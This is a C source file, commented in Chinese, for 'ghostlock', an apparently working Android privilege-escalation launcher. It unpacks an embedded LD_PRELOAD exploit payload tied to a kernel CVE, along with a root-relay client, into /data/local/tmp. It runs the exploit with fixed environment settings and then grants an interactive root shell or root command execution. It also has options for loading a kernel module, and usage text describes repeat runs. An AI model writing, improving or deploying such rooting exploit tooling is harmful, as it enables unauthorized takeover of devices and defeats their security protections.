/*
 * ghostlock — GhostLock 单文件提权入口
 *
 *   adb push ghostlock /data/local/tmp/ && adb shell /data/local/tmp/ghostlock
 *
 * 它把已在本机验证过的两部分内嵌进来：
 *   · cve-2026-43499 的 LD_PRELOAD 载荷（.so）
 *   · hu 客户端（连 root 中继的 @wlz_hu_v3）
 *
 * 流程：
 *   1) 若 root 中继已在（同一 boot 已提权过）→ 直接进 root
 *   2) 否则把内嵌的 .so / hu 释放到 /data/local/tmp/.ghostlock/
 *   3) 以 shell 身份 exec /system/bin/true（LD_PRELOAD + 固定环境变量）
 *      —— 与手工 "LD_PRELOAD=... /system/bin/true" 完全等价
 *   4) 等中继起来，再 exec hu，参数原样透传：
 *        ghostlock                 -> 交互式 root shell
 *        ghostlock -c 'id'         -> 以 root 执行一条命令
 *        ghostlock -f /path/script -> 以 root 执行脚本
 *
 * 设计原则：不碰 exploit 本体、不碰提权时序 —— 只是把那条长命令打包成
 * 一个可执行文件，因此它的可靠性等于手工流程（本机实测一次成功）。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "target.h"

extern const unsigned char gl_cve_start[];
extern const unsigned char gl_cve_end[];
extern const unsigned char gl_hu_start[];
extern const unsigned char gl_hu_end[];

#define EXTRACT_DIR "/data/local/tmp/.ghostlock"
#define SO_PATH EXTRACT_DIR "/cve.so"
#define HU_PATH EXTRACT_DIR "/hu"
#define POISON_PATH "/data/local/tmp/.cve_miscfops_poison"
#define HU_SOCK "wlz_hu_v3"
#define VERSION "1.0 (" GHOSTLOCK_VERSION_STRING ")"

/* 与 docs/实测记录.md 里那条手工命令逐字一致 */
static const char *K_ENV[][2] = {
    {"EXP_LOG", "1"},
    {"ROOTSVC", "1"},
    {"SVC_SID", "73"},
    {"SVC_FINAL_INIT", "1"},
    {"SVC_CTX_NAME", "off"},
    {"EXPLOIT_ATTEMPTS", "8"},
    {"SVC_PERM", "1"},
    {"SKIP_CGROUP", "1"},
    {"SKIP_HU", "1"},
    {"NO_KEEPER", "1"},
    {NULL, NULL},
};

static void msg(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void msg(const char *fmt, ...) {
  va_list ap;
  va_start(ap, fmt);
  vfprintf(stderr, fmt, ap);
  va_end(ap);
  fflush(stderr);
}

static int relay_up(void) {
  int fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (fd < 0) {
    return 0;
  }
  struct sockaddr_un sun;
  memset(&sun, 0, sizeof(sun));
  sun.sun_family = AF_UNIX;
  sun.sun_path[0] = 0;
  size_t n = strlen(HU_SOCK);
  memcpy(sun.sun_path + 1, HU_SOCK, n);
  socklen_t len = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + n);
  int ok = connect(fd, (struct sockaddr *)&sun, len) == 0;
  close(fd);
  return ok;
}

static int write_blob(const char *path, const unsigned char *start,
                      const unsigned char *end) {
  size_t len = (size_t)(end - start);
  int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC | O_NOFOLLOW, 0700);
  if (fd < 0) {
    msg("ghostlock: open %s: %s\n", path, strerror(errno));
    return -1;
  }
  size_t off = 0;
  while (off < len) {
    ssize_t w = write(fd, start + off, len - off);
    if (w <= 0) {
      if (errno == EINTR) {
        continue;
      }
      msg("ghostlock: write %s: %s\n", path, strerror(errno));
      close(fd);
      return -1;
    }
    off += (size_t)w;
  }
  if (fchmod(fd, 0700) != 0) {
    /* 非致命：文件本身的权限位通常已经够用 */
  }
  close(fd);
  struct stat st;
  if (stat(path, &st) != 0 || (size_t)st.st_size != len) {
    msg("ghostlock: %s 大小校验失败\n", path);
    return -1;
  }
  return 0;
}

static int extract(void) {
  struct stat st;
  if (lstat(EXTRACT_DIR, &st) == 0) {
    if (!S_ISDIR(st.st_mode) || st.st_uid != getuid()) {
      msg("ghostlock: %s 已存在且不是当前用户的目录，拒绝使用\n", EXTRACT_DIR);
      return -1;
    }
  } else if (mkdir(EXTRACT_DIR, 0700) != 0 && errno != EEXIST) {
    msg("ghostlock: mkdir %s: %s\n", EXTRACT_DIR, strerror(errno));
    return -1;
  }
  if (write_blob(SO_PATH, gl_cve_start, gl_cve_end) != 0) {
    return -1;
  }
  if (write_blob(HU_PATH, gl_hu_start, gl_hu_end) != 0) {
    return -1;
  }
  return 0;
}

/* 与 preload.c 的 poison_same_boot() 一致：同一 boot 内 CFI 失败过就拒绝再打。 */
static int poison_same_boot(void) {
  char cur[64] = {0}, saved[64] = {0};
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  ssize_t n = read(fd, cur, sizeof(cur) - 1);
  close(fd);
  if (n <= 0) {
    return 0;
  }
  fd = open(POISON_PATH, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  n = read(fd, saved, sizeof(saved) - 1);
  close(fd);
  return n > 0 && strncmp(cur, saved, (size_t)n) == 0;
}

/* 中继的"新鲜度"：直接用 hu 发一条短命令探测（软重启 / 重装 Magisk 后
 * 旧的 adbd cgroup 被清理，socket 可连但命令不通，探测比 connect 可靠）。 */
static int relay_fresh(void) {
  int up = 0;
  FILE *f = popen(HU_PATH " -c \"printf GL_OK\" 2>/dev/null", "r");
  if (f) {
    char buf[128];
    size_t n = fread(buf, 1, sizeof(buf) - 1, f);
    buf[n] = 0;
    up = strstr(buf, "GL_OK") != NULL;
    pclose(f);
  }
  return up;
}

static int run_exploit(void) {
  msg("ghostlock: 开始提权（约 10-40 秒，期间屏幕可能闪一下）...\n");
  pid_t pid = fork();
  if (pid < 0) {
    msg("ghostlock: fork: %s\n", strerror(errno));
    return -1;
  }
  if (pid == 0) {
    for (int i = 0; K_ENV[i][0]; i++) {
      setenv(K_ENV[i][0], K_ENV[i][1], 1);
    }
    /* 透传少量上游开关：KSU_LOAD=1 会在 rootsvc 的 permissive 窗口里调用
     * /data/local/tmp/load_ko_lio 加载设备专用的 kernelsu.ko（见 fops.c 的
     * KSU_LOAD 分支）；EXPLOIT_ATTEMPTS / SLIDE_BASE 允许外部微调。 */
    const char *pass[] = {"KSU_LOAD", "EXPLOIT_ATTEMPTS", "SLIDE_BASE", NULL};
    for (int i = 0; pass[i]; i++) {
      const char *v = getenv(pass[i]);
      if (v && *v) {
        setenv(pass[i], v, 1);
      }
    }
    setenv("LD_PRELOAD", SO_PATH, 1);
    char *argv[] = {(char *)"/system/bin/true", NULL};
    execv("/system/bin/true", argv);
    _exit(127);
  }
  int status = 0;
  pid_t w;
  do {
    w = waitpid(pid, &status, 0);
  } while (w < 0 && errno == EINTR);
  if (w < 0) {
    msg("ghostlock: waitpid: %s\n", strerror(errno));
    return -1;
  }
  if (WIFSIGNALED(status)) {
    msg("ghostlock: exploit 被信号 %d 终止\n", WTERMSIG(status));
    return -1;
  }
  return WIFEXITED(status) ? WEXITSTATUS(status) : -1;
}

static int wait_relay(int seconds) {
  for (int i = 0; i < seconds * 10; i++) {
    if (relay_fresh()) {
      return 0;
    }
    usleep(100000);
  }
  return relay_fresh() ? 0 : -1;
}

static void usage(FILE *f) {
  fprintf(f,
          "ghostlock %s\n"
          "\n"
          "用法:\n"
          "  ghostlock                  提权后进入交互式 root shell\n"
          "  ghostlock -c 'id'          提权后以 root 执行一条命令\n"
          "  ghostlock -f <脚本>        提权后以 root 执行脚本文件\n"
          "  ghostlock --exploit-only   只提权，不起 shell\n"
          "  ghostlock --no-exploit     已有 root 中继时直接进 shell\n"
          "  ghostlock --status         只检查 root 中继是否在\n"
          "  ghostlock --help | --version\n"
          "\n"
          "说明:\n"
          "  · 每台设备每个 boot 只能成功打一次；重复失败会拒绝执行，重启后再试\n"
          "  · 载荷释放到 %s/（.so 与 hu 客户端）\n"
          "  · 重启后若要再次 root，重新运行本程序即可（Magisk 文件会保留）\n",
          VERSION, EXTRACT_DIR);
}

int main(int argc, char **argv) {
  int no_exploit = 0, exploit_only = 0, status_only = 0;
  int first_arg = 1;

  for (int i = 1; i < argc; i++) {
    if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
      usage(stdout);
      return 0;
    }
    if (strcmp(argv[i], "--version") == 0) {
      printf("ghostlock %s\n", VERSION);
      return 0;
    }
    if (strcmp(argv[i], "--status") == 0) {
      status_only = 1;
      first_arg = i + 1;
      break;
    }
    if (strcmp(argv[i], "--no-exploit") == 0) {
      no_exploit = 1;
      first_arg = i + 1;
      continue;
    }
    if (strcmp(argv[i], "--exploit-only") == 0) {
      exploit_only = 1;
      first_arg = i + 1;
      continue;
    }
    first_arg = i;
    break;
  }

  if (status_only) {
    int up = relay_fresh();
    printf("root relay: %s\n", up ? "UP (@wlz_hu_v3)" : "DOWN");
    return up ? 0 : 1;
  }

  int up = relay_fresh();
  if (getuid() == 0 && !up) {
    msg("ghostlock: 当前 uid=0 但没有可用中继；exploit 需要以 shell(2000) "
        "身份运行，请退出 root shell 后直接 `adb shell` 运行\n");
    return 1;
  }

  /* 中继已在时 hu 必然已就位（relay_fresh 就是靠它探测的），不需要再释放
   * 载荷：既省一次写入，也避免在 root shell 里运行本程序时，因为
   * /data/local/tmp/.ghostlock 的属主是 shell(2000) 而被 extract() 拒绝。 */
  if (up) {
    msg("ghostlock: 本 boot 的 root 中继已在，跳过提权\n");
  } else if (!no_exploit) {
    /* 每次运行都重新释放内嵌载荷：提权成功时 .so 会被 exploit 自己 unlink，
     * 中继已在时 hu 也可能缺失，重新写一遍最省心（1 MB 量级，毫秒级）。 */
    if (extract() != 0) {
      return 1;
    }
    if (poison_same_boot()) {
      msg("ghostlock: 本 boot 上一轮 CFI 失败留下污染标记（%s），"
          "必须重启后再试\n", POISON_PATH);
      return 1;
    }
    if (relay_up()) {
      /* socket 还在但命令不通：多半是软重启 / 重装 Magisk 之后中继已被清理
       * （stale listener）。重新跑一遍 exploit 会顶掉它。 */
      msg("ghostlock: 发现失效的旧中继（socket 在但无响应），重新提权接管\n");
    }
    int rc = run_exploit();
    if (rc != 0) {
      msg("\nghostlock: 提权失败（exit=%d）\n", rc);
      if (access(POISON_PATH, F_OK) == 0) {
        msg("  本轮内核状态已污染（%s），必须重启后再试\n", POISON_PATH);
      } else {
        msg("  建议：重启设备后重试（每个 boot 只有一条链）。\n");
        msg("  若刚重启仍然失败，把上面输出和 adb logcat 一起留着排查。\n");
      }
      return 1;
    }
    if (wait_relay(8) != 0) {
      msg("ghostlock: exploit 退出码 0，但 8 秒内没等到 root 中继\n");
      return 1;
    }
    msg("ghostlock: ✓ root 中继已就绪\n");
  } else {
    msg("ghostlock: 指定了 --no-exploit，但中继不存在\n");
    return 1;
  }

  if (exploit_only) {
    printf("OK: root relay up (@%s)\n", HU_SOCK);
    return 0;
  }

  /* 把参数原样交给 hu：无参数时 hu 自己判断是否 tty 并进交互模式 */
  char **hargs = calloc((size_t)(argc - first_arg) + 2, sizeof(char *));
  if (!hargs) {
    return 1;
  }
  hargs[0] = (char *)HU_PATH;
  int n = 1;
  for (int i = first_arg; i < argc; i++) {
    hargs[n++] = argv[i];
  }
  hargs[n] = NULL;

  if (n == 1 && !isatty(STDIN_FILENO)) {
    msg("ghostlock: 提示：当前 stdin 不是 tty。要拿交互式 root shell 请用\n"
        "    adb shell -t %s\n"
        "  或者直接执行命令: %s -c '<命令>'\n",
        "/data/local/tmp/ghostlock", "/data/local/tmp/ghostlock");
  }

  execv(HU_PATH, hargs);
  msg("ghostlock: exec %s: %s\n", HU_PATH, strerror(errno));
  return 127;
}
